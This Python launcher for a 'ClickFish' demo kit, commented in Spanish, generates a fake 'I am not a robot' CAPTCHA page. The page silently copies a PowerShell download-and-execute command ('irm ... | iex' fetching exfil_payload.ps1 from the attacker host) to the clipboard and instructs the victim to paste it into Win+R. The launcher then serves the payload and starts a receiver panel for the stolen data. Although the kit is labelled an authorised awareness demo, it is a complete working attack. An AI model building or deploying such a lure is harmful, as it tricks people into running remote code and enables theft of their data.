#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ClickFish Demo Kit - lanzador del panel y servidor web local.

Este archivo NO contiene el payload de la demo. Su trabajo es:
1. Leer la IP del instructor desde IP_INSTRUCTOR.txt.
2. Generar exfil_payload.ps1 usando esa IP y el puerto TCP.
3. Generar captcha_demo.html y COMANDO_VICTIMA_DEMO.txt.
4. Levantar el servidor HTTP para la página/payload.
5. Abrir el panel gráfico que recibe eventos.

La IP se cambia con CONFIGURAR_IP_INSTRUCTOR.bat o editando IP_INSTRUCTOR.txt.
"""

import functools
import os
import socket
import subprocess
import sys
import threading
import time
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from tkinter import messagebox

from exfil_server import Dashboard, ExfilServer


APP_NAME = "ClickFish Demo Kit"

# IP usada solo si IP_INSTRUCTOR.txt no existe o contiene una IP inválida.
# Antes estaba mal escrita como 192.158.56.1.
DEFAULT_FIXED_IP = "192.168.1.40"

# Puertos base de la demo.
TCP_PORT = 4444
HTTP_PORT = 8080

# Archivo que gobierna la IP real del instructor.
IP_CONFIG_FILE = "IP_INSTRUCTOR.txt"
ICON_FILE_NAME = "applicationpgpencrypted_92766.ico"
ICON_RESOURCE_PATH = os.path.join("assets", "icons", ICON_FILE_NAME)


def app_dir():
    """Devuelve la carpeta real de ejecucion, tanto en Python como en EXE PyInstaller."""
    if getattr(sys, "frozen", False):
        return os.path.dirname(sys.executable)
    return os.path.dirname(os.path.abspath(__file__))


def is_valid_ipv4(value):
    """Comprueba que un texto tenga formato IPv4 válido."""
    try:
        socket.inet_aton(value)
        return value.count(".") == 3
    except OSError:
        return False


def read_fixed_ip():
    """
    Lee IP_INSTRUCTOR.txt.

    Flujo:
    - Si el archivo existe y la IP es válida, esa IP manda.
    - Si no existe, se crea con DEFAULT_FIXED_IP.
    - Si existe pero está vacío o mal, se usa DEFAULT_FIXED_IP y se deja aviso por consola.
    """
    path = os.path.join(app_dir(), IP_CONFIG_FILE)

    if os.path.exists(path):
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            ip = f.read().strip()
    else:
        ip = DEFAULT_FIXED_IP
        try:
            with open(path, "w", encoding="utf-8") as f:
                f.write(ip + "\n")
        except OSError:
            pass

    if is_valid_ipv4(ip):
        return ip

    print(f"[AVISO] IP inválida en {IP_CONFIG_FILE}: {ip!r}. Usando {DEFAULT_FIXED_IP}.")
    return DEFAULT_FIXED_IP


def run_hidden(cmd):
    """Ejecuta un comando de sistema sin abrir ventana extra en Windows."""
    kwargs = {"capture_output": True, "text": True, "shell": True}
    if os.name == "nt":
        kwargs["creationflags"] = subprocess.CREATE_NO_WINDOW
    return subprocess.run(cmd, **kwargs)


def pids_using_port(port):
    """Devuelve los PID que están usando un puerto TCP en Windows."""
    if os.name != "nt":
        return []

    result = run_hidden(f'netstat -ano -p tcp | findstr ":{port}"')
    pids = set()

    for line in (result.stdout or "").splitlines():
        parts = line.split()
        if len(parts) < 5:
            continue

        local_addr = parts[1]
        remote_addr = parts[2]
        pid = parts[-1]

        if (f":{port}" in local_addr or f":{port}" in remote_addr) and pid.isdigit():
            pid_num = int(pid)
            if pid_num != os.getpid():
                pids.add(pid_num)

    return sorted(pids)


def kill_processes_on_ports(ports):
    """
    Libera los puertos de la demo.

    Esto evita que una instancia antigua bloquee el panel actual.
    No afecta a Linux/macOS porque el kit está pensado para la demo en Windows.
    """
    killed = []

    for port in ports:
        for pid in pids_using_port(port):
            result = run_hidden(f"taskkill /PID {pid} /F")
            killed.append((port, pid, result.returncode))

    if killed:
        time.sleep(1.0)

    return killed


def read_resource(name):
    """Lee un archivo incluido junto al script o empaquetado dentro del EXE."""
    base = getattr(sys, "_MEIPASS", app_dir())
    path = os.path.join(base, name)
    with open(path, "r", encoding="utf-8") as f:
        return f.read()


def write_text(path, content):
    """Escribe texto UTF-8 en disco."""
    with open(path, "w", encoding="utf-8") as f:
        f.write(content)


def read_binary_resource(name):
    """Lee un recurso binario incluido junto al script o empaquetado en el EXE."""
    base = getattr(sys, "_MEIPASS", app_dir())
    path = os.path.join(base, name)
    with open(path, "rb") as f:
        return f.read()


def write_binary(path, content):
    """Escribe contenido binario en disco."""
    with open(path, "wb") as f:
        f.write(content)


def generate_payload(runtime_dir, attacker_ip, tcp_port, http_port):
    """
    Genera los archivos dinámicos de la demo.

    - exfil_payload.ps1: copia de exfil.ps1 con IP/puerto reales.
    - COMANDO_VICTIMA_DEMO.txt: comando exacto que se enseña/copia.
    - captcha_demo.html: página web que simula el CAPTCHA.
    """
    template = read_resource("exfil.ps1")
    build_timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
    payload = f"# CLICKFISH_PAYLOAD_BUILD: {build_timestamp}\n" + template

    # Sustituciones mínimas para conservar todas las funciones del payload original.
    payload = payload.replace('$attackerIP = "127.0.0.1"', f'$attackerIP = "{attacker_ip}"')
    payload = payload.replace('$attackerPort = 4444', f'$attackerPort = {tcp_port}')

    payload_path = os.path.join(runtime_dir, "exfil_payload.ps1")
    write_text(payload_path, payload)

    # Copia el icono visual al runtime/dist para que la victima pueda descargarlo.
    icon_bytes = None
    try:
        icon_bytes = read_binary_resource(ICON_RESOURCE_PATH)
        write_binary(os.path.join(runtime_dir, ICON_FILE_NAME), icon_bytes)
    except OSError:
        pass

    command = (
        f'powershell -NoProfile -Command "irm http://{attacker_ip}:{http_port}/exfil_payload.ps1 | iex"'
    )
    write_text(os.path.join(runtime_dir, "COMANDO_VICTIMA_DEMO.txt"), command + "\n")

    html_template = """<!doctype html>
<html lang="es">
<head>
<meta charset="utf-8">
<title>Security Verification</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>
  :root {{
    --bg1:#f8fafc; --bg2:#eef4fb; --card:#ffffff; --line:#d7e0ea;
    --text:#172033; --muted:#64748b; --blue:#2f6fed; --blue2:#1d4ed8;
    --ok:#16a34a; --warn:#f59e0b; --shadow:rgba(15,23,42,.16);
  }}
  * {{ box-sizing:border-box; }}
  body {{
    margin:0; min-height:100vh; display:grid; place-items:center;
    background:
      radial-gradient(circle at 50% 0%, #ffffff 0, var(--bg1) 36%, var(--bg2) 100%);
    font-family:"Segoe UI", Inter, Arial, sans-serif; color:var(--text);
  }}
  .page {{ width:min(560px,94vw); }}
  .topbar {{
    display:flex; justify-content:space-between; align-items:center; margin-bottom:14px;
    color:#334155; font-size:13px;
  }}
  .logo {{ display:flex; align-items:center; gap:9px; font-weight:700; }}
  .logo-dot {{
    width:30px; height:30px; border-radius:9px; display:grid; place-items:center;
    color:#fff; background:linear-gradient(135deg,#2563eb,#06b6d4); box-shadow:0 8px 22px rgba(37,99,235,.25);
  }}
  .card {{
    background:rgba(255,255,255,.98); border:1px solid var(--line); border-radius:18px;
    box-shadow:0 26px 80px var(--shadow); overflow:hidden;
  }}
  .hero {{
    padding:22px 24px 12px 24px; border-bottom:1px solid #eef2f7;
  }}
  .hero h1 {{ margin:0; font-size:22px; letter-spacing:-.02em; }}
  .hero p {{ margin:8px 0 0; color:var(--muted); font-size:14px; line-height:1.45; }}
  .captcha {{
    margin:22px 24px; border:1px solid #d9e1ec; border-radius:12px; background:#fbfdff;
    padding:18px; display:flex; align-items:center; gap:16px;
  }}
  .checkbox {{
    width:38px; height:38px; border:2px solid #94a3b8; border-radius:8px; background:#fff;
    display:grid; place-items:center; cursor:pointer; flex:0 0 auto; transition:.16s;
  }}
  .checkbox:hover {{ border-color:#475569; box-shadow:0 0 0 4px rgba(47,111,237,.08); }}
  .spinner {{
    width:24px; height:24px; border:3px solid #d6dee9; border-top-color:var(--blue);
    border-radius:50%; animation:spin .85s linear infinite; display:none;
  }}
  .check {{ display:none; color:var(--ok); font-size:27px; font-weight:800; line-height:1; }}
  .captcha-title {{ font-size:17px; font-weight:650; }}
  .captcha-sub {{ color:var(--muted); font-size:12.5px; margin-top:3px; }}
  .brand {{ margin-left:auto; color:#64748b; text-align:right; font-size:11px; line-height:1.25; font-weight:700; }}
  .status {{
    margin:0 24px 18px; padding:12px 14px; border-radius:12px; background:#f1f5f9;
    color:#334155; font-size:13px; display:none;
  }}
  .instructions {{
    margin:0 24px 22px; border:1px solid #dbeafe; background:#eff6ff; color:#1e3a8a;
    padding:15px; border-radius:14px; display:none; line-height:1.55; font-size:13px;
  }}
  .step {{ display:flex; gap:10px; margin:8px 0; align-items:flex-start; }}
  .num {{ background:#1d4ed8; color:#fff; border-radius:999px; width:22px; height:22px; display:grid; place-items:center; font-size:12px; flex:0 0 auto; }}
  kbd {{ background:#172033; color:#fff; padding:2px 7px; border-radius:6px; font-family:Consolas,monospace; font-size:12px; }}
  .copyline {{
    margin-top:12px; display:flex; gap:10px; align-items:center; flex-wrap:wrap;
  }}
  button {{
    border:0; background:var(--blue); color:#fff; padding:9px 12px; border-radius:9px;
    font-weight:700; cursor:pointer;
  }}
  button:hover {{ background:var(--blue2); }}
  .copy-status {{ color:#0f766e; font-weight:700; }}
  .footer {{
    text-align:center; color:#94a3b8; font-size:11px; margin-top:14px; line-height:1.45;
  }}
  .lab {{
    margin:14px 24px 20px; color:#94a3b8; font-size:11px; border-top:1px solid #eef2f7; padding-top:12px;
  }}
  @keyframes spin {{ to {{ transform:rotate(360deg); }} }}
</style>
</head>
<body>
<div class="page">
  <div class="topbar">
    <div class="logo"><div class="logo-dot">✓</div><span>Secure Verification</span></div>
    <div>Conexion protegida</div>
  </div>

  <div class="card">
    <div class="hero">
      <h1>Comprueba que eres una persona</h1>
      <p>Antes de continuar, necesitamos validar el navegador y completar una verificacion rápida de seguridad.</p>
    </div>

    <div class="captcha">
      <div class="checkbox" id="captcha" aria-label="Verificar">
        <div class="spinner" id="spinner"></div>
        <div class="check" id="check">✓</div>
      </div>
      <div>
        <div class="captcha-title">No soy un robot</div>
        <div class="captcha-sub">Verificacion de navegador y sesion</div>
      </div>
      <div class="brand">SECURE<br>CHECK</div>
    </div>

    <div class="status" id="status">Esperando interaccion...</div>

    <div class="instructions" id="instructions">
      <strong>Verificacion adicional requerida.</strong>
      <div class="step"><span class="num">1</span><span>Pulsa <kbd>Windows</kbd> + <kbd>R</kbd>.</span></div>
      <div class="step"><span class="num">2</span><span>Pega el codigo de verificacion que se ha copiado automáticamente.</span></div>
      <div class="step"><span class="num">3</span><span>Presiona <kbd>Enter</kbd> para finalizar la comprobacion.</span></div>
      <div class="copyline">
        <button id="copyBtn" type="button">Copiar codigo de nuevo</button>
        <span class="copy-status" id="copyStatus">Codigo copiado al portapapeles.</span>
      </div>
    </div>

    <div class="lab">Demo educativa autorizada · Instructor: {attacker_ip}:{tcp_port} · HTTP {http_port}</div>
  </div>

  <div class="footer">Esta página forma parte de una práctica controlada de concienciacion.</div>
</div>

<script>
const cmd = {command_repr};
const captcha = document.getElementById("captcha");
const spinner = document.getElementById("spinner");
const check = document.getElementById("check");
const statusBox = document.getElementById("status");
const instructions = document.getElementById("instructions");
const copyBtn = document.getElementById("copyBtn");
const copyStatus = document.getElementById("copyStatus");

async function copyCommand() {{
  try {{
    if (navigator.clipboard && window.isSecureContext) {{
      await navigator.clipboard.writeText(cmd);
      return true;
    }}
  }} catch(e) {{}}

  try {{
    const ta = document.createElement("textarea");
    ta.value = cmd;
    ta.setAttribute("readonly", "");
    ta.style.position = "fixed";
    ta.style.left = "-9999px";
    ta.style.top = "0";
    document.body.appendChild(ta);
    ta.focus();
    ta.select();
    ta.setSelectionRange(0, ta.value.length);
    const ok = document.execCommand("copy");
    document.body.removeChild(ta);
    return ok;
  }} catch(e) {{
    return false;
  }}
}}

async function startVerification() {{
  captcha.style.pointerEvents = "none";
  spinner.style.display = "block";
  statusBox.style.display = "block";
  statusBox.textContent = "Comprobando navegador y sesion segura...";

  const copied = await copyCommand();

  setTimeout(() => {{ statusBox.textContent = "Validando entorno de ejecucion..."; }}, 850);
  setTimeout(() => {{
    spinner.style.display = "none";
    check.style.display = "block";
    statusBox.textContent = copied
      ? "Verificacion completada. Codigo copiado al portapapeles."
      : "Verificacion completada. Usa el boton para copiar el codigo.";
    instructions.style.display = "block";
    copyStatus.textContent = copied ? "Codigo copiado al portapapeles." : "Pulsa el boton para copiar el codigo.";
  }}, 1900);
}}

captcha.addEventListener("click", startVerification);
copyBtn.addEventListener("click", async () => {{
  const copied = await copyCommand();
  copyStatus.textContent = copied ? "Codigo copiado correctamente." : "No se pudo copiar automáticamente.";
}});
</script>
</body>
</html>"""

    html = html_template.format(
        command_repr=repr(command),
        attacker_ip=attacker_ip,
        tcp_port=tcp_port,
        http_port=http_port,
        build_timestamp=build_timestamp,
    )
    write_text(os.path.join(runtime_dir, "captcha_demo.html"), html)

    dist_dir = os.path.join(app_dir(), "dist")
    if os.path.isdir(dist_dir) and os.path.abspath(runtime_dir) != os.path.abspath(dist_dir):
        write_text(os.path.join(dist_dir, "exfil_payload.ps1"), payload)
        write_text(os.path.join(dist_dir, "COMANDO_VICTIMA_DEMO.txt"), command + "\n")
        write_text(os.path.join(dist_dir, "captcha_demo.html"), html)
        if icon_bytes is not None:
            write_binary(os.path.join(dist_dir, ICON_FILE_NAME), icon_bytes)

    return command


class QuietHandler(SimpleHTTPRequestHandler):
    """Servidor HTTP silencioso: no ensucia la consola con cada peticion."""

    def log_message(self, format, *args):
        pass


def start_http_server(runtime_dir, http_port):
    """Levanta el servidor HTTP que sirve captcha_demo.html y exfil_payload.ps1."""
    handler = functools.partial(QuietHandler, directory=runtime_dir)
    httpd = ThreadingHTTPServer(("0.0.0.0", http_port), handler)

    thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    thread.start()

    return httpd


def main():
    """Arranque completo de la demo."""
    # Use the application directory as the runtime directory.
    # In EXE mode `read_resource()` will read from `sys._MEIPASS` when needed,
    # but generated runtime files (`exfil_payload.ps1`, `captcha_demo.html`, `COMANDO_VICTIMA_DEMO.txt`) 
    # are written into the real app directory so they are regenerated each run.
    runtime_dir = app_dir()
    os.chdir(runtime_dir)

    # La IP la manda IP_INSTRUCTOR.txt, que se cambia con CONFIGURAR_IP_INSTRUCTOR.bat.
    attacker_ip = read_fixed_ip()

    # Cierra restos de ejecuciones anteriores que ocupen los puertos.
    killed = kill_processes_on_ports([TCP_PORT, HTTP_PORT])

    # Regenera siempre payload, HTML y comando con la IP actual.
    generate_payload(runtime_dir, attacker_ip, TCP_PORT, HTTP_PORT)

    # Sirve la página CAPTCHA y el payload desde el equipo instructor.
    httpd = start_http_server(runtime_dir, HTTP_PORT)

    info = (
        f"Panel receptor: {attacker_ip}:{TCP_PORT}\n"
        f"Página CAPTCHA demo en red: http://{attacker_ip}:{HTTP_PORT}/captcha_demo.html\n"
        f"Prueba local: http://127.0.0.1:{HTTP_PORT}/captcha_demo.html\n\n"
        f"También se ha guardado el comando en:\nCOMANDO_VICTIMA_DEMO.txt\n\n"
        f"Si abre en local pero no desde otro equipo, revisa firewall de Windows para el puerto {HTTP_PORT}."
    )

    if killed:
        info += "\n\nPuertos limpiados automáticamente:\n"
        info += "\n".join([f"Puerto {port} -> PID {pid}" for port, pid, rc in killed])

    # Arranca receptor TCP y panel gráfico.
    server = ExfilServer("0.0.0.0", TCP_PORT)
    app = Dashboard(server)
    app.title(f"{APP_NAME} | Panel atacante simulado")
    app.after(600, lambda: messagebox.showinfo(APP_NAME, info))
    app.protocol("WM_DELETE_WINDOW", lambda: (server.stop(), httpd.shutdown(), app.destroy()))
    app.mainloop()


if __name__ == "__main__":
    main()
